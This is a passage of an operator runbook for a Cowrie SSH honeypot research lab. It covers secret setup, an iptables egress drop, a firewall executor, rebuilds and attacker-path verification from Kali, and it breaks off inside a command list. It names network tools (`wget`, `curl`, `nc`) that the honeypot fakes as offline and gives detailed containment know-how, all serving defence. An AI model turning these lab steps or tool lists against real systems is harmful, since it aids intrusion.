# Owner task guides

**Purpose (D-231):** every task that needs the project owner gets a complete guide covering:
1. why the task is needed;
2. what to do;
3. where to do it;
4. the exact commands or actions;
5. the expected output;
6. how to check that it worked;
7. what to send back.

Claude finishes every independent step first and continues with whatever depends on a task as soon as you report it done.

**Rules for every task:**
- Never paste a secret, token or password into the chat. Checks below print only "set"/"missing", lengths and hashes.
- Never change the VM's NAT adapter (`ens33`), its default route or the VM-to-host link.
- Run commands on the Ubuntu VM from the repository root, `~/projects/Main-Repo`, unless the guide says Kali or Windows.
- If any output differs from "Expected", stop and send the output as it is. Don't try to fix it.

**Status legend:**
- **NOW**: can be done today.
- **LATER (after X)**: the guide is complete, but the task becomes due when phase X lands. Claude will tell you, and will repeat the guide in chat.

| ID | Task | Status |
|---|---|---|
| OT-01 | Review, approve the commit of, and push the reconstruction (and later commits) | NOW |
| OT-02 | Approve a download of `cowrie==3.1.5` for local trial tests (only if asked) | Only if Claude asks |
| OT-03 | Complete `.env` (missing tokens and modes) | Done (checked 2026-11-23 by key presence and length only: the five tokens are set and distinct, `FIREWALL_EXECUTOR_GID` is set, mode 600) |
| OT-04 | Install the Cowrie egress drop | Done 2026-11-22 (verify PASS) |
| OT-05 | Install the firewall executor | Done 2026-11-22 (health ok, GID 972 in `.env`) |
| OT-06 | Inventory the running containers and Docker networks | Done 2026-11-22: every container is a declared compose service; the 172.19.0.0/16 bridge is `management_plane` (A-02 resolved) |
| OT-07 | Back up the platform database | Done before OT-11 (`platform.sqlite3.bak-20261121`, `.bak-20261122` and the schema-1 copy exist) |
| OT-08 | Rebuild the Cowrie image with extension v3 and restart Cowrie | Done: the D-244 activation build ran with OT-11 (`b875c10`, trial 53/53), and OT-11's health check shows all eight profiles bound (2026-11-22) |
| OT-09 | Lab verification of every deception action (VM and Kali) | Done: run 2 passed on 2026-11-22 (D-244); run 1 found the D-242 defect |
| OT-10 | Phase 14 live verification (L14-1 to L14-8) | Done 2026-11-22: run 3 passed all but L14-7 (helper hang, fixed by D-294); the L14-7 redo passed (`T13: PASS`, block restored) |
| OT-11 | Start the application stack and step through shadow → act-frozen → act-learn (L15) | Done 2026-11-22: L15-1 to L15-8 pass, burst included (step h) |
| OT-12 | Decide where persona campaigns run, then run or authorize them | Decided 2026-11-22: VM by Claude (go-ahead per run) plus Kali by you (D-322); the runs are OT-19 |
| OT-13 | Optional human attacker sessions from Kali | LATER (Phase 13C) |
| OT-14 | Approve the persona library and the Phase 13C acceptance plan | Done 2026-11-22: "Approve, cap 20" (D-321) |
| OT-15 | Decide how brute force is treated by the connection-flood trigger (R-13) | Decided 2026-11-22: (a), only logins count (D-290) |
| OT-16 | Decide whether personas may use TRAIN-split command sequences | Decided 2026-11-22: yes (D-323); TEST never |
| OT-17 | Open the updated playbook in Word and check its layout | NOW |
| OT-18 | Review, commit, merge and push Phase 11 v2 (adaptive agent) | NOW |
| OT-19 | Phase 13C live campaign: mode switches, egress captures, Kali probes (acceptance plan steps 1–4) | DONE 2026-11-24: stages A–D, probes 0–10, final-evaluation switches, back to shadow, image IDs recorded (PHASE13C_REPORT §13) |
| OT-20 | Agent v2, Stage 4: rebuild ai-core from `mc-agent-v2`, install the warm start, switch to `ADAPTIVE_AGENT=v2` and verify it in the lab (pre-flight, L15 checks, restart recovery, AC13C-6) | DONE 2026-11-27: every check PASS, d and e redone with their pre-flight, finished in v2 shadow (D-344; PHASE11_V3_REPORT, OT-20) |
| OT-21 | Phase 16: build and start the Flask dashboard, open it from the management side (AC16-5, AC16-6 part 1) | Done (build, start, bind, health reported 2026-12-04; Claude checked pages and refresh) |
| OT-22 | Phase 16: compare the dashboard with the database for one live Kali session (AC16-2) | Done: RESULT: PASS |
| OT-23 | Phase 16: download a STIX and a PDF report through the dashboard (AC16-4) | Done: both SHA-256 match |
| OT-24 | Phase 16: confirm from Kali that port 8501 is unreachable (AC16-6) | Done: refused from Kali |
| OT-25 | Phase 16: capture screenshots in Light and Dark mode for Phase 20 | Done 2026-12-04: the owner approved the Light and Dark colours; no folder needed (D-364) |
| OT-26 | Phase 16: rebuild the dashboard with the live-data fixes (D-362) and check three lines | Done 2026-12-04: healthy, all three lines as expected (D-363) |
| OT-27 | Phase 17: approve the official STIX validator download and validate sample bundles (AC17-2) | Done 2026-12-04: the owner's redo on `3315395` passed all three samples (project and official), exit 0 (D-374) |
| OT-28 | Phase 17: back up the database, check out `phase17-reports`, rebuild and start ai-core | Done 2026-12-04 on `1d0af98` (D-375); OT-29 step a picks up one later wording fix |
| OT-29 | Phase 17: one normal and one contained live Kali session, reports with the dashboard stopped, open the PDFs on screen and in print preview (AC17-1, 3 to 7) | Run 2026-12-04 on `e024046`: both sessions pass L17-1 to L17-7, downloads match, `finish` printed `ALL LIVE CHECKS PASS` (D-376); one item open, OT-29b |
| OT-29b | Phase 17: open the normal session's own 8-page report on screen and in print preview (the file named in the OT-29 reply was an older report) | Done 2026-12-05: readable, print preview fine, nothing clipped or confusing (D-377); Phase 17 READY |
| OT-30 | Agent v2: commit your dashboard edits, rebuild ai-core from `integration-v2-reports` (schema 5) and check v2 shadow with the Phase 17 reports | DONE 2026-12-07: schema 5, pre-flight, L15-1 and L15-2 PASS, report ready; lab in v2 shadow (D-346) |
| OT-31 | Agent v2, Stage 5: A/A (rule-v2 twice), pilot (candidate and rule-v2), pinned n; arm switches, pre-flights and go-aheads by you, runs and analyses by Claude | DONE 2026-12-10: four runs clean, A/A no drift, pilot σ_UB 0.931, n_run 140 pinned, back to shadow (D-348) |
| OT-32 | Agent v2, Stage 7: the live confirmation, four arms of 140 sessions on held-out 6000–6139 (candidate, rule-v2, random, static-a), analysed once | NOW (D-349), one arm at a time |
| OT-33 | Dashboard and report redesign: rebuild the dashboard (and, for the new PDF report, ai-core) and look at it (D-400 to D-403) | Steps a and b DONE 2026-12-11 (run 2, driven by Claude on the owner's order, owner typed the sudo password): built from `rl-adaptive-reconstruction` `a38289f`, started from the main checkout; ai-core `Up` (shadow, rule fallback as before, no Traceback), dashboard `Up (healthy)`, both `curl` checks as expected, live code identical to `a38289f`. Rebuilt again the same way at `db361fb` after your first look (D-405, the session timeline redrawn; live code identical, ai-core on the real folders, shadow). Rebuilt a third time at `c1b1030` for the visual redesign (D-406, Signal Line, blood red; dashboard and ai-core, the PDF colours follow the new light tokens; live code identical, real folders, shadow). Rebuilt a fourth time at `363f62b`, dashboard only, for the category-standard look (D-407; dark red #B02727; live code identical, healthy). **Step c (your look) OPEN** |
| OT-34 | Bring ai-core back onto the real data folders after OT-33 run 1, and load the dashboard fixes | DONE 2026-12-11 (checked by Claude from the running containers: ai-core on the real folders, the two dashboard fixes live, the worktree folders gone) |
| OT-35 | Hybrid classification: rebuild ai-core with the prefix model and the dashboard, check in shadow, return to your mode (D-422 to D-427) | DONE 2026-12-22: every check matched (session `62d0bf63c9ea`: prefix model loaded, `cdp-rules-v2`, 6 live updates and the close classification by DistilBERT, 9 shadow decisions, table `ec736076`); back in `act-frozen`. Your look found three gaps in how it is shown, fixed by D-428/D-429 (OT-36) |
| OT-36 | Hybrid view fixes: rebuild ai-core and the dashboard (classification over time, both sides shown, commands in every technique view, report v5, technique rules covering the fallback), check with one Kali session (D-428, D-429) | NOW (after the owner's go-ahead) |
| OT-37 | Dashboard additions: sign-in and admin page, session filters, Statistics and Techniques screens with three.js 3D charts; rebuild the dashboard only and make the first sign-in (D-430 to D-435) | DONE 2026-12-25: steps a to d run by Claude in your terminal from `694da63` (you typed sudo), every line as expected (image `Built`, `Up (healthy)`, both three.js hashes in the image, `302` to `/login`, `401` for live blocks, no traceback, ai-core not restarted); your first sign-in and look: "everything is good". The sign-in card's fine print was then removed on your request (D-438) |

---

## OT-01 — Review, commit and push the reconstruction

1. **Why:** the reconstruction changes many documents. Nothing is committed until you say so, and the VM has no GitHub credentials, so only you can push.
2. **What:** review the change list, tell Claude to commit, then push the branch.
3. **Where:** Ubuntu VM terminal, repository root.
4. **Commands:**
   - Review the change list:
     ```bash
     cd ~/projects/Main-Repo
     git status --short
     git diff --stat
     ```
     The full list with reasons is `docs/RECONSTRUCTION_PLAN.md` §9.
   - Tell Claude in chat: **"Commit the reconstruction"**. Claude commits on branch `rl-adaptive-reconstruction`.
   - Push. Git asks for a username and password: the username is `honeynetproject`; the password is a GitHub *personal access token* with "Contents: read and write" on `honeynetproject/Main-Repo`. Create one at github.com → Settings → Developer settings → Fine-grained tokens. Don't store the token in the repository.
     ```bash
     git push -u origin rl-adaptive-reconstruction
     ```
5. **Expected:** `git push` ends with `* [new branch] rl-adaptive-reconstruction -> rl-adaptive-reconstruction`. This branch contains all earlier unpushed work too: the audit remediation, 13A and 13B.
6. **Verify:**
   ```bash
   git rev-parse HEAD
   git ls-remote origin refs/heads/rl-adaptive-reconstruction
   ```
   Both lines must show the same hash.
7. **Send back:** the two hashes, or the error text.

## OT-02 — Approve a Cowrie 3.1.5 download for local trial tests (only if Claude asks)

1. **Why:** the extension's `twisted.trial` tests need the real Cowrie 3.1.5 classes. A copy from 2026-11-19 sits on the VM's temporary filesystem; if it is gone, it has to be downloaded from PyPI again. Downloads need your approval.
2. **What:** say yes or no. Claude runs the commands.
3. **Where:** chat.
4. **Commands Claude would run** (in a session scratch directory, never in the repository):
   ```bash
   python3 -m venv <scratch>/venv-cowrie && <scratch>/venv-cowrie/bin/pip install cowrie==3.1.5
   ```
   This downloads Cowrie 3.1.5 and its dependencies, Twisted included (tens of MB), from pypi.org.
5. **Expected:** Claude reports that the installed `getCommand` source hash matches the pin `65b935ba…`.
6. **Verify:** Claude shows the hash comparison and the trial results.
7. **Send back:** "OT-02 approved" or "OT-02 not approved". If you decline, the trial tests run only in your image build (OT-08).

## OT-03 — Complete `.env`

1. **Why:** the services refuse to work without their API tokens (D-191), the Safety Guard needs its own token for the disconnect route, and modes must be explicit. Your `.env` currently has only the Cowrie control token.
2. **What:** add the missing keys with fresh random values and keep the file private.
3. **Where:** Ubuntu VM, repository root.
4. **Commands:**
   ```bash
   cd ~/projects/Main-Repo
   cp -p .env .env.bak-$(date +%Y%m%d)
   for k in AI_CORE_API_TOKEN CONTROLLER_API_TOKEN GUARD_API_TOKEN CDP_GUARD_TOKEN; do
     if ! grep -q "^$k=." .env; then sed -i "/^$k=/d" .env; echo "$k=$(python3 -c 'import secrets; print(secrets.token_urlsafe(32))')" >> .env; fi
   done
   grep -q '^ORCHESTRATOR_MODE=' .env || echo 'ORCHESTRATOR_MODE=shadow' >> .env
   grep -q '^GUARD_MODE=' .env || echo 'GUARD_MODE=detect' >> .env
   chmod 600 .env
   ```
5. **Expected:** no output.
6. **Verify** (prints no secret):
   ```bash
   python3 - <<'EOF'
   import os
   kv = dict(l.split('=', 1) for l in open('.env').read().splitlines() if '=' in l and not l.startswith('#'))
   keys = ['CDP_CONTROL_TOKEN', 'CDP_GUARD_TOKEN', 'AI_CORE_API_TOKEN', 'CONTROLLER_API_TOKEN', 'GUARD_API_TOKEN']
   for k in keys:
       v = kv.get(k, '')
       print(k, 'set' if len(v) >= 32 else 'MISSING-OR-SHORT', len(v))
   print('all distinct:', len({kv.get(k) for k in keys}) == len(keys))
   print('ORCHESTRATOR_MODE =', kv.get('ORCHESTRATOR_MODE'), '| GUARD_MODE =', kv.get('GUARD_MODE'))
   print('file mode:', oct(os.stat('.env').st_mode & 0o777))
   EOF
   ```
   Expected: five lines ending in `set 43` (or another length of at least 32); `all distinct: True`; `shadow` and `detect`; `file mode: 0o600`.
7. **Send back:** the verification output.

## OT-04 — Install the Cowrie egress drop

1. **Why:** defence in depth for the rule that no deception profile opens an outbound connection (D-218, D-177). It also gives the lab a counter to show that nothing left.
2. **What:** install the systemd unit that adds one DOCKER-USER rule for Cowrie's address 172.28.0.10.
3. **Where:** Ubuntu VM, repository root. It needs `sudo`.
4. **Commands:**
   ```bash
   sudo install -m 0755 deploy/egress/cdp-cowrie-egress.sh /usr/local/sbin/cdp-cowrie-egress
   sudo install -m 0644 deploy/egress/cdp-cowrie-egress.service /etc/systemd/system/
   sudo systemctl daemon-reload && sudo systemctl enable --now cdp-cowrie-egress.service
   sudo deploy/egress/cdp-cowrie-egress.sh verify
   ```
5. **Expected:** the last command prints `…: PASS - outbound connection from Cowrie refused or dropped`.
6. **Verify:**
   ```bash
   systemctl is-active cdp-cowrie-egress.service
   sudo iptables -L DOCKER-USER -v -n | grep 172.28.0.10
   ```
   Expected: `active`, and one DROP rule for source 172.28.0.10.
7. **Send back:** the output of all three commands.

## OT-05 — Install the firewall executor

1. **Why:** the independent Safety Guard needs it to block an attacker's address at Cowrie's SSH port (Phase 14). The agent never uses it.
2. **What:** run the installer, put the printed group id into `.env`, and check health.
3. **Where:** Ubuntu VM, repository root. It needs `sudo`; the installer installs `ipset` with apt if it is missing, which needs the NAT link to be up.
4. **Commands:**
   ```bash
   sudo deploy/firewall-executor/install.sh
   ```
   Copy the printed number into `.env`, replacing `<gid>`:
   ```bash
   sed -i '/^FIREWALL_EXECUTOR_GID=/d' .env && echo 'FIREWALL_EXECUTOR_GID=<gid>' >> .env
   sudo python3 -I -c 'import socket; s=socket.socket(socket.AF_UNIX); s.connect("/run/cdp-firewall/executor.sock"); s.sendall(b"{\"op\":\"health\"}\n"); print(s.recv(4096).decode())'
   ```
   Don't use `nc -U` for the socket: Ubuntu's AppArmor profile for `nc.openbsd` refuses it, even under sudo ("disconnected path", because the executor runs in its own mount namespace). Python is not confined that way (2026-11-22, OT-10 run 1).
5. **Expected:** the installer prints `FIREWALL_EXECUTOR_GID=<number>`. The health call prints a JSON line starting `{"ok": true, "rule_present": true`.
6. **Verify:**
   ```bash
   systemctl is-active cdp-firewall-executor.service
   sudo ipset list cdp_blocked | head -8
   grep -c '^FIREWALL_EXECUTOR_GID=[0-9]' .env
   ```
   Expected: `active`; a set named `cdp_blocked` with no members; `1`.
7. **Send back:** the installer output, the health line and the verification output.

## OT-06 — Inventory containers and networks (done 2026-11-22: A-02 resolved, Phase 14 report §12)

1. **Why:** the 2026-11-20 audit found a non-Cowrie container attached to `control_plane` and an undeclared `172.19.0.0/16` bridge (A-02). It must be identified before any compose change.
2. **What:** list them. This is read-only.
3. **Where:** Ubuntu VM. It needs `sudo`.
4. **Commands:**
   ```bash
   sudo docker ps -a --format 'table {{.Names}}\t{{.Image}}\t{{.Status}}\t{{.Networks}}'
   sudo docker network ls
   for n in $(sudo docker network ls -q); do sudo docker network inspect -f '{{.Name}} {{range .IPAM.Config}}{{.Subnet}}{{end}} {{range $k,$v := .Containers}}{{$v.Name}}={{$v.IPv4Address}} {{end}}' $n; done
   ```
5. **Expected:** a table that includes the `cowrie` container, and the network list.
6. **Verify:** nothing to check; Claude analyses the output.
7. **Send back:** all output.

## OT-07 — Back up the platform database

1. **Why:** the new ai-core migrates the schema to version 3 (three new tables, nothing else changes; D-278). It also copies the database itself before migrating (`platform.sqlite3.bak-schema2-<UTC>`), but your own copy, taken while nothing writes, is the reference.
2. **What:** copy the database file and confirm the copy is identical.
3. **Where:** Ubuntu VM, repository root.
4. **Commands:**
   ```bash
   ls -l data/app/db/
   sudo cp -p data/app/db/platform.sqlite3 data/app/db/platform.sqlite3.bak-$(date +%Y%m%d)
   sudo sha256sum data/app/db/platform.sqlite3 data/app/db/platform.sqlite3.bak-*
   ```
5. **Expected:** two identical hashes.
6. **Verify:** compare the two hashes.
7. **Send back:** the `ls -l` and `sha256sum` output.

## OT-08 — Rebuild the Cowrie image with extension v3 and restart Cowrie (DUE again)

1. **Why:** the deception actions live in the Cowrie extension.
   - **What is running now:** the extension v3 build of `afad9d0` (OT-08, 2026-11-22), on which OT-09 run 2 passed every check.
   - **What this build adds:** only the D-244 configuration. Its `lab_verified_modules` lists all ten modules, so `/health` reports all eight profiles as supported, the profiles the controller may bind. The extension code is unchanged.
   - **Trial suites:** the build runs the extension's three trial suites against the real Cowrie classes: 53 tests, including "no profile ever opens a connection" and the D-242 type-ahead tests.
   - **Build history:** `successes=29` was extension v2 (`3d2ec71`), `successes=50` the `8d704c66` build, and `successes=53` the `afad9d0` build and this one.
   - **Behaviour change** (already true since the `8d704c66` build): every session answers `wget`, `curl`, `nc`, `tftp` and `ftpget` as if the honeypot had no network (D-218), also when no profile was applied.
2. **What:** build from a clean, committed tree, restart Cowrie, and check the extension's health.
3. **Where:** Ubuntu VM, repository root. It needs `sudo`. Claude will say when the Phase 13 v2 code is committed. Prerequisite: `CDP_CONTROL_TOKEN` in `.env` (OT-03).
4. **Commands:**
   - Move your untracked copy of the run-2 evidence aside first. The commit adds the same file, and Git may refuse to merge over an untracked file at that path:
     ```bash
     mv docs/phases/evidence/phase13v2_lab.json reports/phase13v2/phase13v2_lab.owner-copy.json
     ```
   - Then bring the checkout to the commit Claude names in chat, and make sure that is what you build. A build of an older commit silently produces an older extension:
     ```bash
     git merge --ff-only phase13-v2-deception-layer
     cmp reports/phase13v2/phase13v2_lab.owner-copy.json docs/phases/evidence/phase13v2_lab.json   # must print nothing (identical)
     git status --short --untracked-files=no     # must print nothing (untracked files, e.g. the audit/ records, may stay)
     git log -1 --oneline                        # must show the commit Claude named in chat
     grep -c cdpdeception cowrie/Dockerfile      # must print 6; 0 means this checkout still has extension v2: stop
     ```
   - Then build, start and check:
   ```bash
   sudo -E deploy/build.sh     # add --ml for the DistilBERT ai-core image
   sudo docker compose up -d cowrie
   sudo docker compose ps cowrie
   sudo docker compose exec cowrie /cowrie/cowrie-env/bin/python3 -c "import urllib.request,os,json; h=json.load(urllib.request.urlopen(urllib.request.Request('http://172.28.0.10:2224/internal/v1/health', headers={'Authorization':'Bearer '+os.environ['COWRIE_OUTPUT_CDPCONTROL_TOKEN']}))); print({k:h.get(k) for k in ('extension_version','extension_commit','hook_ok','deny_set_ok','applicable_profiles','supported_profiles','egress_fallback')}); print('pins ok:', all(p['ok'] for p in h['pins'].values()), '| content ok:', all(c['ok'] for c in h['content'].values()))"
   ```
5. **Expected:**
   - the build log ends with `build log kept in reports/build/build-….log`, and the trial section ends with `PASSED (successes=53)`. If it shows `successes=50` or `successes=29`, an older commit was built: stop and send it;
   - `docker compose ps` shows `cowrie` as `running (healthy)`;
   - the first health line shows `extension_version: cdp-cowrie-ext-v3`, an `extension_commit` equal to the first 12 characters of the commit Claude named, `hook_ok: True`, `deny_set_ok: True`, all eight profiles in `applicable_profiles`, **all eight profiles in `supported_profiles`** (D-244; before this build it was `[]`), and `egress_fallback: None`;
   - the second line shows `pins ok: True | content ok: True`.
   - On this VM `sudo` prints `preserving the entire environment is not supported, '-E' is ignored`. That is harmless: `build.sh` takes the commit from git itself, and compose reads `.env`.
6. **Verify:**
   ```bash
   grep -E "PASSED|FAILED" reports/build/build-*.log | tail -3
   ```
   It must show no FAILED line.
7. **Send back:** the `git log -1 --oneline` line, that grep output, the `ps` line and the **two lines printed by the last command of step 4** (a dict and a `pins ok:` line). The container log (`docker compose logs`) is not the health line.

## OT-09 — Lab verification of every deception action (done: run 2 passed on 2026-11-22)

1. **Why:** the agent may use an action only after its effect has been verified on the real honeypot (D-217, D-233, T09-v2). This run produces that evidence. Afterwards Claude records the verified modules in a dated decision, which needs one more rebuild (OT-08 again) before the controller binds them.
   - **Run 1** (2026-11-22, the `8d704c66` build) passed 79 of 80 checks. The one FAIL was real: under Profile C, lines typed while a command waits were dropped. D-242 fixed this, and D-243 made the tool and its checks catch it. Run 1's evidence stays in the repository (`docs/phases/evidence/phase13v2_lab_run1.json`).
   - **Run 2** repeats every step on the rebuilt Cowrie, so all the evidence comes from one build.
2. **What:**
   - From the VM, apply every profile to a live SSH session and check the before/after transcripts and Cowrie's JSONL.
   - Check that two concurrent sessions stay isolated.
   - Run the attacker path from Kali.
   - Compare the Cowrie egress counter before and after the run.

   Every probe targets documentation addresses (192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24), so even a broken extension could not make the honeypot contact anything. Nothing here changes a firewall rule: the iptables commands only **read** the counters.
3. **Where:**
   - **Machines:** the Ubuntu VM (repository root) and the Kali VM (10.77.10.20).
   - **Script:** `scripts/phase13v2/deception_lab_test.py`. It is standard library only, and the same file runs on Kali.
   - **Prerequisites:** OT-08 done (extension v3 running); `CDP_CONTROL_TOKEN` and `CDP_CONTROL_URL` in `.env` (OT-03); the Cowrie egress drop installed (OT-04).
   - **Credentials:** the VM steps read the test credential from `data/cowrie/etc/userdb.txt` and never print it or the token. On Kali you type a test credential from that file yourself. Each line there has the form `user:x:password`. At the user prompt type only the user name (the text before the first `:`), and at the password prompt only the password (the text after the second `:`). A user `*` means any name, a password `*` means any password, and a password starting with `!` is a deny rule, so don't use that line.
   - **SSH server:** the VM runs none (nothing listens on port 22), so copying the script to Kali needs Kali's SSH server for the length of the task. Any other way you copied `cowrie_lab_test.py` to Kali in Phase 13 works too.
   - **Duration:** about 10 minutes.
4. **Commands.** On the VM, from `~/projects/Main-Repo`:
   - Keep run 1's outputs aside, so run 2 starts from a fresh evidence file (they are git-ignored or untracked; nothing is deleted):
     ```bash
     mv reports/phase13v2 reports/phase13v2-run1
     mv docs/phases/evidence/phase13v2_lab.json reports/phase13v2-run1/
     ```
   - Check that the checkout is the commit Claude names (OT-08 already merged it), and that the egress drop is in place:
     ```bash
     git merge --ff-only phase13-v2-deception-layer
     git status --short --untracked-files=no
     git log -1 --oneline
     sudo deploy/egress/cdp-cowrie-egress.sh status
     ```
   - Capture the egress counters before the run (the whole DOCKER-USER chain, read only):
     ```bash
     mkdir -p reports/phase13v2
     sudo iptables -L DOCKER-USER -v -n -x > reports/phase13v2/egress_before.txt
     ```
   - Smoke test with one profile (about 30 s), then all eight (about 5 min), then the isolation check:
     ```bash
     .venv/bin/python scripts/phase13v2/deception_lab_test.py vm-actions --profiles SAFE_BASELINE
     .venv/bin/python scripts/phase13v2/deception_lab_test.py vm-actions
     .venv/bin/python scripts/phase13v2/deception_lab_test.py isolation
     ```
   - **On Kali,** start the SSH server for the copy:
     ```bash
     sudo systemctl start ssh
     ```
   - **On the VM,** copy the script over. Replace `<kali-user>` with your Kali login, usually `kali`:
     ```bash
     scp scripts/phase13v2/deception_lab_test.py <kali-user>@10.77.10.20:~/
     ```
   - **On Kali,** run the attacker path. It asks for a honeypot user and password: take one from `data/cowrie/etc/userdb.txt` on the VM (an entry whose password is `*` accepts any password). Don't paste it into the chat.
     ```bash
     python3 ~/deception_lab_test.py kali --out ~/phase13v2_kali.json
     ```
   - **On the VM,** fetch and import the Kali result, capture the counters after, and compare them:
     ```bash
     scp <kali-user>@10.77.10.20:~/phase13v2_kali.json reports/phase13v2/
     .venv/bin/python scripts/phase13v2/deception_lab_test.py import-kali reports/phase13v2/phase13v2_kali.json
     sudo iptables -L DOCKER-USER -v -n -x > reports/phase13v2/egress_after.txt
     .venv/bin/python scripts/phase13v2/deception_lab_test.py egress reports/phase13v2/egress_before.txt reports/phase13v2/egress_after.txt
     ```
   - **On Kali,** stop the SSH server again:
     ```bash
     sudo systemctl stop ssh
     ```
5. **Expected:**
   - **merge, status and log:**
     - the merge fast-forwards, or says `Already up to date.`;
     - `git status` prints nothing;
     - `git log` shows the commit Claude named.
   - **`cdp-cowrie-egress.sh status`:** one line `-A DOCKER-USER -s 172.28.0.10/32 ! -d 172.28.0.0/24 … --comment cdp-cowrie-egress -j DROP`. If it prints `cdp-cowrie-egress: NOT in place`, stop and do OT-04 first. The egress check cannot pass without that rule, and the tool never counts any other rule in its place.
   - **`mv`:** both commands print nothing. If the second says the file does not exist, that is fine: run 1's evidence is already in the repository.
   - **Smoke run:** `SAFE_BASELINE: PASS 7 / 7`, then `PASS 7 / 7 -> docs/phases/evidence/phase13v2_lab.json`. A traceback or `FAIL` here means stop and send it. The full run replaces the smoke entry. A `<profile>.driver` FAIL means that profile's scripted session stalled; the other profiles still run.
   - **`vm-actions`:** one line per profile, then the summary:
     ```
     SAFE_BASELINE: PASS 7 / 7
     PROFILE_A: PASS 6 / 6
     PROFILE_B: PASS 10 / 10
     PROFILE_C: PASS 9 / 9
     PROFILE_D: PASS 7 / 7
     PROFILE_E: PASS 9 / 9
     PROFILE_F: PASS 8 / 8
     PROFILE_G: PASS 9 / 9
     PASS 65 / 65 -> docs/phases/evidence/phase13v2_lab.json
     ```
   - **`isolation`:** `isolation: PASS 4 / 4`, then `PASS 4 / 4 -> …`.
   - **`kali`:** nine `[PASS]` lines, then `PASS 9 / 9 -> …/phase13v2_kali.json`:
     - `K.ssh_port` shows `open`;
     - `K.control_port_host` shows `refused`;
     - `K.control_port_direct` shows `error:101` (or `timeout`, `refused` or `error:113`);
     - six egress tools fail as offline.
   - **`import-kali`:** `kali: PASS 10 / 10`, then `PASS 10 / 10 -> …`.
   - **`egress`:** `egress: PASS 2 / 2`, `PASS 2 / 2 -> …` and `PASS - 0 outbound packets from Cowrie`.
6. **Verify:**
   ```bash
   python3 -c "import json; d=json.load(open('docs/phases/evidence/phase13v2_lab.json')); print(d['overall'], {p: v['pass'] for p, v in d['profiles'].items()})"
   ```
   Expected:
   - `{'complete': True, 'pass': True}`;
   - all eight profiles with `True`.

   Raw transcripts are in the git-ignored `reports/phase13v2/`. They contain no credential or token.
7. **Send back:**
   - the outputs of `git log -1 --oneline` and of `cdp-cowrie-egress.sh status`;
   - the summary lines of every run (`… PASS n / n`);
   - every `[FAIL]` or `FAIL` line exactly as printed, plus any traceback;
   - the verify line.

   Claude reads `docs/phases/evidence/phase13v2_lab.json` directly. Don't commit it: Claude will.

## OT-10 — Phase 14 live verification, L14-1 to L14-8 (done 2026-11-22: run 3, then the L14-7 redo passed at 18:53 UTC)

1. **Why:** containment must be proven live and independent of the agent before Kali-originated learning runs (D-225; Phase 14 AC14-3 to AC14-9; Phase 13C T2 needs it).
   - **Run 1:** `nc -U` was refused by AppArmor, and `ssh -N -L` never sent a forwarding request.
   - **Run 2:** L14-1 to L14-3 passed. The rest failed on the guide itself: the pasted helper functions were lost in a new terminal, so Kali was never unblocked, and the desktop session stopped `sudo reboot`. The code was then fixed (R-13, R-11, R-09: D-290 to D-292) and the helper written (D-293).
   - **Run 3** (helper at `c9ead18`): `setup`, L14-1 to L14-6, `l14-7-before`, L14-8 and `finish` passed. `l14-7-after` recorded nothing: the helper hung in `reboot_check.sh` twice (D-294).
     - **Why it hung:** the helper captured the script's output but left its input on your terminal. sudo then ran the script in the background of a terminal of its own. The first check that reads its input, `docker compose exec -T`, was stopped by the system (SIGTTIN), and sudo never resumed it.
     - **Why your password showed:** sudo had switched your terminal to pass-through, so what you typed went to the stopped script and was echoed.
     - The executor did restore Kali's block at both boots (15:47 and 15:59 UTC), but the L14-7 check itself never ran.
   - **Fixed since (D-294):**
     - each step starts with `sudo -v`, and no captured command can read your terminal;
     - `reboot_check.sh` prints each check live and gives up on a check after 20 s;
     - `l14-8` and `finish` refuse to run while L14-7 is pending, because both unblock Kali.
2. **What:**
   - Bring the checkout to the fixed commit. The tab still hanging from run 3 is already closed.
   - Redo L14-7 only: block Kali, reboot, check, then `finish`.
   - L14-8 already passed and is not repeated.
   - Nothing is rebuilt or re-installed: the executor and the images are unchanged.
3. **Where:**
   - Ubuntu VM, in the repository root `~/projects/Main-Repo`, and Kali.
   - Use the honeypot test user from `data/cowrie/etc/userdb.txt`. Type it yourself and never paste it into the chat.
   - **Run `sudo -v` before every step** and type your sudo password there. A step never needs it again; if a prompt ever appears inside a step's output, stop and send the output.
4. **Commands:**
   - **a. Close the hanging tab** where `l14-7-after` hung since 20:51 local time (17:51 UTC). **Done** at about 18:25 UTC: its processes are gone and nothing was recorded.
   - **b. Bring the checkout to the fix** (done 2026-11-22, before the redo). The merge cannot overwrite run 3's evidence file, so move the file aside first, then compare it with the committed copy:
     ```bash
     cd ~/projects/Main-Repo
     git status --short --untracked-files=no
     mv docs/phases/evidence/phase14_lab.json ~/phase14_lab.run3.json
     git merge --ff-only phase14-ot10-reboot-fix
     cmp ~/phase14_lab.run3.json docs/phases/evidence/phase14_lab.json && echo identical
     git log -1 --oneline
     ```
   - **c. The L14-7 redo, in this order** (done: `l14-7-before` 18:48, reboot 18:49, L14-7 PASS 18:53, `finish` PASS 18:54 UTC). Block Kali (the helper switches the guard to `enforce` and asks you for the Kali trigger):
     ```bash
     sudo -v && .venv/bin/python scripts/phase14/lab_checks.py l14-7-before
     ```
     When it ends with `PASS`, save your work and reboot. This also ends the desktop session:
     ```bash
     sudo systemctl reboot -i
     ```
     After the reboot, open a terminal and check. The `reboot_check.sh` lines appear one by one:
     ```bash
     cd ~/projects/Main-Repo
     sudo -v && .venv/bin/python scripts/phase14/lab_checks.py l14-7-after
     ```
     Only if `l14-7-after` ends with `PASS`, put the lab back:
     ```bash
     sudo -v && .venv/bin/python scripts/phase14/lab_checks.py finish
     ```
     If `l14-7-after` ends with `FAIL`, stop and send its whole output; `finish` would refuse anyway. Only if Claude asks for it: `finish --abandon-l14-7` puts the lab back without L14-7 and records that.
   - **For reference only (not part of this redo): a full run, in this order.** Run `sudo -v` before each step, and **L14-7 must pass before `l14-8`**:
     ```bash
     sudo -v && .venv/bin/python scripts/phase14/lab_checks.py setup
     sudo -v && .venv/bin/python scripts/phase14/lab_checks.py l14-1
     sudo -v && .venv/bin/python scripts/phase14/lab_checks.py l14-2
     sudo -v && .venv/bin/python scripts/phase14/lab_checks.py l14-3
     sudo -v && .venv/bin/python scripts/phase14/lab_checks.py l14-4
     sudo -v && .venv/bin/python scripts/phase14/lab_checks.py l14-5
     sudo -v && .venv/bin/python scripts/phase14/lab_checks.py l14-6
     sudo -v && .venv/bin/python scripts/phase14/lab_checks.py l14-7-before
     sudo systemctl reboot -i
     sudo -v && .venv/bin/python scripts/phase14/lab_checks.py l14-7-after
     sudo -v && .venv/bin/python scripts/phase14/lab_checks.py l14-8
